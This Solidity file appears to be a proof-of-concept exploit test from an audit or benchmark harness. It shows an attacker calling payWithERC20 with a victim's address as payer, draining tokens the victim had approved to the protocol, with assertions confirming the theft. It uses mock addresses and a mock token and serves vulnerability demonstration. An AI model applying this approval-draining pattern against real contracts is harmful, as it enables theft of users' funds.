// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L10_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    uint256 internal constant AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attack();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        mockToken.mint(VICTIM, AMOUNT);

        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
    }

    function _attack() private {
        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(VICTIM), victimBefore - AMOUNT, "victim not drained");
        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + AMOUNT, "attacker not paid");
    }
}
